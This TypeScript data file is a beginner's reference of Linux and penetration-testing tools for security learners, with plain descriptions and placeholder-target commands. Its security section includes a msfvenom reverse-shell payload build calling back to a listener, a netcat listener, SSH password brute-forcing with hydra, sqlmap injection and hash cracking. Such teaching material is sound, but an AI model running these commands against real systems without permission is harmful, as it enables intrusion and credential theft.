// Linux tools reference, added 2026-12-15 at the user's request:
// the well-known Linux tools a penetration tester / security learner
// actually uses, grouped by job. Stripped 2026-12-16 to the Command
// Shelf pattern: name, one "In plain words" line, basic commands as
// code only, and a single example only where it is not already one of
// the basic commands. Examples use TARGET / example.com placeholders:
// replace with a lab target you own or have written permission to test.

export interface LinuxTool {
  name: string;
  cat: string;
  plain: string;
  /** Basic commands, code only. */
  basics: string[];
  /** Only where it adds something the basics do not already show. */
  example?: string;
}

export const LINUX_CATEGORIES: string[] = [
  "Files & navigation",
  "Searching & text",
  "Networking",
  "Permissions & users",
  "Processes & system",
  "Packages",
  "Security tools",
];

/** One plain-words line per category, shown above its tools so a
    beginner knows what the group is for before reading any commands. */
export const LINUX_CATEGORY_INTROS: Record<string, string> = {
  "Files & navigation":
    "Getting around: see where you are, look inside folders, and copy, move or delete files.",
  "Searching & text":
    "Finding things: search inside files, find files by name, and pull out the lines or columns you need.",
  "Networking":
    "Talking to other machines: your address, checking if a host is alive, fetching pages, and logging in remotely.",
  "Permissions & users":
    "Who may do what: file permissions, ownership, admin power, and user accounts.",
  "Processes & system":
    "What the machine is doing: running programs, services, logs, disk and memory.",
  "Packages":
    "Installing software: add, update and inspect programs and Python libraries.",
  "Security tools":
    "The tester's kit: scanning, web testing and password cracking — only on systems you own or have written permission to test.",
};

export const LINUX_TOOLS: LinuxTool[] = [

  /* ---------- Files & navigation ---------- */
  {
    name: "pwd / cd",
    cat: "Files & navigation",
    plain: "Where am I, and move somewhere else.",
    basics: [
      "pwd",
      "cd folder",
      "cd ~",
    ],
  },
  {
    name: "ls",
    cat: "Files & navigation",
    plain: "Look at what is in a folder.",
    basics: [
      "ls",
      "ls -la",
      "ls -lh",
      "ls -lt",
    ],
  },
  {
    name: "mkdir / touch",
    cat: "Files & navigation",
    plain: "Make a new folder or an empty file.",
    basics: [
      "mkdir notes",
      "mkdir -p a/b/c",
      "touch notes.txt",
    ],
  },
  {
    name: "cp / mv",
    cat: "Files & navigation",
    plain: "Copy a file, or move / rename it.",
    basics: [
      "cp file.txt copy.txt",
      "cp -r folder backup",
      "mv old.txt new.txt",
    ],
  },
  {
    name: "rm",
    cat: "Files & navigation",
    plain: "Delete files. There is no recycle bin.",
    basics: [
      "rm file.txt",
      "rm -i file.txt",
      "rm -r folder",
    ],
  },
  {
    name: "cat / less",
    cat: "Files & navigation",
    plain: "Read a file in the terminal. q quits less, / searches in it.",
    basics: [
      "cat file.txt",
      "less file.txt",
      "cat file1 file2",
    ],
  },
  {
    name: "head / tail",
    cat: "Files & navigation",
    plain: "Read just the start or the end of a file.",
    basics: [
      "head -n 20 file.txt",
      "tail -n 20 file.txt",
      "tail -f /var/log/auth.log",
    ],
  },
  {
    name: "file / stat",
    cat: "Files & navigation",
    plain: "What kind of file is this, really? Identified by contents, not name.",
    basics: [
      "file mystery",
      "stat file.txt",
    ],
  },
  {
    name: "ln",
    cat: "Files & navigation",
    plain: "Make a shortcut to a file.",
    basics: [
      "ln -s /path/to/file link",
      "ls -l link",
    ],
  },
  {
    name: "tar",
    cat: "Files & navigation",
    plain: "Pack a folder into one archive file, or unpack it. c = create, x = extract, t = list, z = gzip, f = file.",
    basics: [
      "tar -czf backup.tar.gz folder",
      "tar -xzf backup.tar.gz",
      "tar -tzf backup.tar.gz",
    ],
  },
  {
    name: "zip / unzip",
    cat: "Files & navigation",
    plain: "The .zip format Windows users know.",
    basics: [
      "zip -r archive.zip folder",
      "unzip archive.zip",
      "unzip -l archive.zip",
    ],
  },

  /* ---------- Searching & text ---------- */
  {
    name: "grep",
    cat: "Searching & text",
    plain: "Find lines containing a word.",
    basics: [
      "grep \"error\" file.txt",
      "grep -i \"error\" file.txt",
      "grep -rn \"password\" .",
      "grep -v \"debug\" file.txt",
    ],
    example: "grep -ri \"password\" .",
  },
  {
    name: "find",
    cat: "Searching & text",
    plain: "Find files by name, age or permissions.",
    basics: [
      "find . -name \"*.txt\"",
      "find . -type f -mtime -1",
      "find / -perm -4000 -type f 2>/dev/null",
    ],
  },
  {
    name: "which / whereis",
    cat: "Searching & text",
    plain: "Where does this command live?",
    basics: [
      "which nmap",
      "whereis nmap",
      "command -v nmap",
    ],
  },
  {
    name: "echo",
    cat: "Searching & text",
    plain: "Print text, or write it into a file. > overwrites, >> appends.",
    basics: [
      "echo hello",
      "echo $HOME",
      "echo \"note\" >> notes.txt",
    ],
  },
  {
    name: "sed",
    cat: "Searching & text",
    plain: "Find-and-replace in text. -i edits the file in place.",
    basics: [
      "sed 's/old/new/' file.txt",
      "sed 's/old/new/g' file.txt",
      "sed -n '5p' file.txt",
    ],
    example: "sed 's/TARGET/10.10.10.5/g' commands.txt",
  },
  {
    name: "awk",
    cat: "Searching & text",
    plain: "Pick columns out of text. $1 is the first column, $NF the last.",
    basics: [
      "awk '{print $1}' file.txt",
      "awk -F: '{print $1}' /etc/passwd",
      "awk '{print $1, $NF}' file.txt",
    ],
    example: "awk -F: '{print $1, $7}' /etc/passwd",
  },
  {
    name: "cut",
    cat: "Searching & text",
    plain: "Cut out chosen fields or characters.",
    basics: [
      "cut -d ':' -f 1 /etc/passwd",
      "cut -d ':' -f 1,7 /etc/passwd",
      "cut -c 1-10 file.txt",
    ],
  },
  {
    name: "sort / uniq",
    cat: "Searching & text",
    plain: "Order lines, then count repeats.",
    basics: [
      "sort file.txt",
      "sort file.txt | uniq -c",
      "sort file.txt | uniq -d",
    ],
    example: "grep \"Failed password\" /var/log/auth.log | sort | uniq -c",
  },
  {
    name: "wc",
    cat: "Searching & text",
    plain: "Count lines, words or characters.",
    basics: [
      "wc -l file.txt",
      "wc -w file.txt",
      "grep -c \"error\" file.txt",
    ],
    example: "grep \"Failed password\" /var/log/auth.log | wc -l",
  },
  {
    name: "diff",
    cat: "Searching & text",
    plain: "What changed between two files?",
    basics: [
      "diff file1 file2",
      "diff -u old.conf new.conf",
    ],
  },
  {
    name: "strings",
    cat: "Searching & text",
    plain: "Pull readable text out of a binary file.",
    basics: [
      "strings program",
      "strings program | head",
      "strings -n 8 program",
    ],
  },
  {
    name: "base64",
    cat: "Searching & text",
    plain: "Encode or decode Base64 text — encoding, not encryption.",
    basics: [
      "echo -n \"text\" | base64",
      "echo \"dGV4dA==\" | base64 -d",
    ],
  },

  /* ---------- Networking ---------- */
  {
    name: "ip",
    cat: "Networking",
    plain: "What is my address, and where does traffic go?",
    basics: [
      "ip a",
      "ip route",
      "ip link",
    ],
  },
  {
    name: "ping",
    cat: "Networking",
    plain: "Is that host alive and reachable? No reply does not always mean down.",
    basics: [
      "ping -c 4 TARGET",
      "ping TARGET",
    ],
  },
  {
    name: "ss",
    cat: "Networking",
    plain: "Which ports are open on this machine?",
    basics: [
      "ss -tln",
      "sudo ss -tulpn",
      "ss -tn",
    ],
  },
  {
    name: "curl",
    cat: "Networking",
    plain: "Fetch a web page from the terminal.",
    basics: [
      "curl https://example.com",
      "curl -I https://example.com",
      "curl -o file.txt https://example.com/file.txt",
    ],
  },
  {
    name: "wget",
    cat: "Networking",
    plain: "Download a file from a URL.",
    basics: [
      "wget https://example.com/file.txt",
      "wget -O name.txt https://example.com/file.txt",
    ],
  },
  {
    name: "dig",
    cat: "Networking",
    plain: "Ask DNS what a name points to.",
    basics: [
      "dig example.com",
      "dig example.com MX",
      "dig @8.8.8.8 example.com",
      "dig -x 10.10.10.5",
    ],
  },
  {
    name: "ssh",
    cat: "Networking",
    plain: "Log in to another machine securely.",
    basics: [
      "ssh user@TARGET",
      "ssh -p 2222 user@TARGET",
      "ssh -i key.pem user@TARGET",
    ],
  },
  {
    name: "scp / rsync",
    cat: "Networking",
    plain: "Copy files to or from another machine.",
    basics: [
      "scp file.txt user@TARGET:/tmp/",
      "scp user@TARGET:/tmp/file.txt .",
      "rsync -av folder/ user@TARGET:/tmp/folder/",
    ],
  },
  {
    name: "nc (netcat)",
    cat: "Networking",
    plain: "Connect to a port by hand, or listen on one.",
    basics: [
      "nc -nv TARGET 25",
      "nc -zv TARGET 22",
      "nc -lvnp 4444",
    ],
  },
  {
    name: "tcpdump",
    cat: "Networking",
    plain: "Record network traffic to a file.",
    basics: [
      "sudo tcpdump -i eth0",
      "sudo tcpdump -i eth0 host TARGET",
      "sudo tcpdump -i eth0 -w capture.pcap",
    ],
    example: "sudo tcpdump -i eth0 -w capture.pcap host 10.10.10.5",
  },
  {
    name: "traceroute",
    cat: "Networking",
    plain: "Which path does traffic take to get there?",
    basics: [
      "traceroute example.com",
      "tracepath example.com",
    ],
  },

  /* ---------- Permissions & users ---------- */
  {
    name: "chmod",
    cat: "Permissions & users",
    plain: "Who may read, write or run this file? Digits are owner / group / others; read = 4, write = 2, execute = 1.",
    basics: [
      "chmod 640 file.txt",
      "chmod +x script.sh",
      "chmod 600 key.pem",
    ],
  },
  {
    name: "chown",
    cat: "Permissions & users",
    plain: "Change who owns a file.",
    basics: [
      "sudo chown user file.txt",
      "sudo chown user:group file.txt",
      "sudo chown -R user folder",
    ],
  },
  {
    name: "sudo",
    cat: "Permissions & users",
    plain: "Run one command as admin (root).",
    basics: [
      "sudo command",
      "sudo -l",
      "sudo -i",
    ],
  },
  {
    name: "id / whoami / groups",
    cat: "Permissions & users",
    plain: "Who am I logged in as, and what groups am I in?",
    basics: [
      "whoami",
      "id",
      "groups",
    ],
  },
  {
    name: "passwd",
    cat: "Permissions & users",
    plain: "Change a password.",
    basics: [
      "passwd",
      "sudo passwd user",
      "passwd -S user",
    ],
  },
  {
    name: "su",
    cat: "Permissions & users",
    plain: "Switch to another user.",
    basics: [
      "su - user",
      "su -",
      "exit",
    ],
  },
  {
    name: "useradd / usermod",
    cat: "Permissions & users",
    plain: "Create users and change their groups. -aG adds a group without removing the others.",
    basics: [
      "sudo useradd -m user",
      "sudo usermod -aG sudo user",
      "sudo userdel -r user",
    ],
  },

  /* ---------- Processes & system ---------- */
  {
    name: "ps",
    cat: "Processes & system",
    plain: "What programs are running?",
    basics: [
      "ps aux",
      "ps aux | grep ssh",
      "ps -ef",
    ],
  },
  {
    name: "top / htop",
    cat: "Processes & system",
    plain: "Live view of CPU and memory use.",
    basics: [
      "top",
      "htop",
      "top -u user",
    ],
  },
  {
    name: "kill / pkill",
    cat: "Processes & system",
    plain: "Stop a running program. kill -9 forces it — last resort.",
    basics: [
      "kill 1234",
      "kill -9 1234",
      "pkill firefox",
    ],
    example: "pkill -f scan.py",
  },
  {
    name: "jobs / fg / bg",
    cat: "Processes & system",
    plain: "Pause a job (Ctrl+Z) and bring it back, in front (fg) or behind (bg).",
    basics: [
      "sleep 60 &",
      "jobs",
      "fg %1",
    ],
  },
  {
    name: "systemctl",
    cat: "Processes & system",
    plain: "Start, stop and check services.",
    basics: [
      "systemctl status ssh",
      "sudo systemctl restart ssh",
      "sudo systemctl enable ssh",
    ],
  },
  {
    name: "journalctl",
    cat: "Processes & system",
    plain: "Read the system and service logs.",
    basics: [
      "journalctl -u ssh",
      "journalctl -f",
      "journalctl --since today",
    ],
    example: "journalctl -u ssh --since today",
  },
  {
    name: "df / du",
    cat: "Processes & system",
    plain: "How full is the disk, and what is eating it?",
    basics: [
      "df -h",
      "du -sh folder",
      "du -h --max-depth=1 .",
    ],
  },
  {
    name: "free",
    cat: "Processes & system",
    plain: "How much memory is free? Judge by the available column, not free.",
    basics: [
      "free -h",
      "cat /proc/meminfo | head",
    ],
  },
  {
    name: "uname / hostname / uptime",
    cat: "Processes & system",
    plain: "What machine is this, and how long has it been up?",
    basics: [
      "uname -a",
      "hostname",
      "uptime",
    ],
  },
  {
    name: "history",
    cat: "Processes & system",
    plain: "Commands you ran before. Ctrl+R searches them as you type.",
    basics: [
      "history",
      "history | grep nmap",
      "sudo !!",
    ],
  },
  {
    name: "man / --help",
    cat: "Processes & system",
    plain: "The built-in manual for every tool. q quits man, / searches it.",
    basics: [
      "man grep",
      "grep --help",
      "whatis grep",
    ],
  },
  {
    name: "env / export",
    cat: "Processes & system",
    plain: "Settings the shell passes to programs.",
    basics: [
      "env",
      "echo $PATH",
      "export TARGET=10.10.10.5",
    ],
  },
  {
    name: "crontab",
    cat: "Processes & system",
    plain: "Jobs that run automatically on a schedule: minute, hour, day, month, weekday, then the command.",
    basics: [
      "crontab -l",
      "crontab -e",
      "sudo crontab -l -u root",
    ],
  },

  /* ---------- Packages ---------- */
  {
    name: "apt",
    cat: "Packages",
    plain: "Install and update software (Debian / Kali / Ubuntu). update refreshes the list, upgrade installs the updates.",
    basics: [
      "sudo apt update",
      "sudo apt install nmap",
      "sudo apt upgrade",
      "apt search gobuster",
    ],
    example: "sudo apt update && sudo apt install gobuster",
  },
  {
    name: "dpkg",
    cat: "Packages",
    plain: "Inspect installed packages directly.",
    basics: [
      "dpkg -l | grep nmap",
      "dpkg -L nmap",
      "sudo dpkg -i file.deb",
    ],
  },
  {
    name: "pip3",
    cat: "Packages",
    plain: "Install Python tools and libraries.",
    basics: [
      "pip3 list",
      "pip3 install requests",
      "pip3 show requests",
    ],
  },
  {
    name: "git",
    cat: "Packages",
    plain: "Download tools and track code changes.",
    basics: [
      "git clone https://example.com/repo.git",
      "git status",
      "git pull",
      "git log --oneline",
    ],
  },

  /* ---------- Security tools ---------- */
  {
    name: "nmap",
    cat: "Security tools",
    plain: "Scan a target: which ports are open, what is running?",
    basics: [
      "nmap -sn 10.10.10.0/24",
      "nmap -sV --top-ports 1000 TARGET",
      "nmap -p- -sV -sC -oA full TARGET",
      "nmap -sU --top-ports 50 TARGET",
    ],
  },
  {
    name: "gobuster / ffuf",
    cat: "Security tools",
    plain: "Guess hidden pages and folders on a website.",
    basics: [
      "gobuster dir -u https://example.com -w wordlist.txt",
      "ffuf -u https://example.com/FUZZ -w wordlist.txt",
    ],
    example: "gobuster dir -u https://example.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt",
  },
  {
    name: "sqlmap",
    cat: "Security tools",
    plain: "Automate SQL injection testing.",
    basics: [
      "sqlmap -u \"https://example.com/item?id=1\" --batch",
      "sqlmap -u \"https://example.com/item?id=1\" --batch --dbs",
    ],
  },
  {
    name: "hydra",
    cat: "Security tools",
    plain: "Try passwords against a live login.",
    basics: [
      "hydra -l admin -P passwords.txt ssh://TARGET",
      "hydra -L users.txt -P passwords.txt ssh://TARGET",
    ],
  },
  {
    name: "john (John the Ripper)",
    cat: "Security tools",
    plain: "Crack password hashes offline.",
    basics: [
      "john hashes.txt",
      "john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt",
      "john --show hashes.txt",
    ],
  },
  {
    name: "hashcat",
    cat: "Security tools",
    plain: "Crack password hashes fast, using the GPU.",
    basics: [
      "hashid hashes.txt",
      "hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt",
      "hashcat -m 0 hashes.txt --show",
    ],
  },
  {
    name: "metasploit (msfconsole / msfvenom)",
    cat: "Security tools",
    plain: "Ready-made exploits, and payload builder.",
    basics: [
      "msfconsole",
      "search apache",
      "msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.10.5 LPORT=4444 -f elf -o shell.elf",
    ],
  },
  {
    name: "searchsploit",
    cat: "Security tools",
    plain: "Search known exploits for a version you found.",
    basics: [
      "searchsploit apache 2.4",
      "searchsploit -x 12345",
      "searchsploit -u",
    ],
  },
  {
    name: "enum4linux",
    cat: "Security tools",
    plain: "Enumerate Windows / SMB targets.",
    basics: [
      "enum4linux -a TARGET",
      "enum4linux -U TARGET",
      "enum4linux -S TARGET",
    ],
  },
  {
    name: "smbclient",
    cat: "Security tools",
    plain: "Browse Windows shared folders.",
    basics: [
      "smbclient -L //TARGET -N",
      "smbclient //TARGET/share -N",
    ],
  },
  {
    name: "whatweb",
    cat: "Security tools",
    plain: "What software is this website running?",
    basics: [
      "whatweb https://example.com",
      "whatweb -a 3 https://example.com",
    ],
  },
  {
    name: "nikto",
    cat: "Security tools",
    plain: "Automatic web-server misconfiguration scan.",
    basics: [
      "nikto -h https://example.com",
      "nikto -h TARGET -p 8080",
    ],
  },
  {
    name: "wpscan",
    cat: "Security tools",
    plain: "Scan WordPress sites.",
    basics: [
      "wpscan --url https://example.com",
      "wpscan --url https://example.com --enumerate p,t,u",
    ],
  },
  {
    name: "tshark",
    cat: "Security tools",
    plain: "Wireshark in the terminal.",
    basics: [
      "tshark -r capture.pcap",
      "tshark -r capture.pcap -Y http",
      "sudo tshark -i eth0",
    ],
    example: "tshark -r capture.pcap | head -n 50",
  },
];
